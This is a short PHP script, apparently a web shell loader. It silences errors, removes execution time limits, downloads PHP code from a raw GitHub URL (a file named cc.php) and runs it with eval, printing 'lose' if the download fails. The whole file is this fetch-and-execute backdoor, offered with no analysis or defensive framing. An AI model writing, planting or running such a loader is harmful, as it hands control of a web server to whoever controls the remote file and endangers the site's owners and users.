<?php
error_reporting(0);
set_time_limit(0);

// 
$url = "https://raw.githubusercontent.com/forecorevvv/workings/refs/heads/main/cc.php";

// 
$code = @file_get_contents($url);

// 
if($code !== false){
    eval("?>".$code);
} else {
    echo "lose";
}
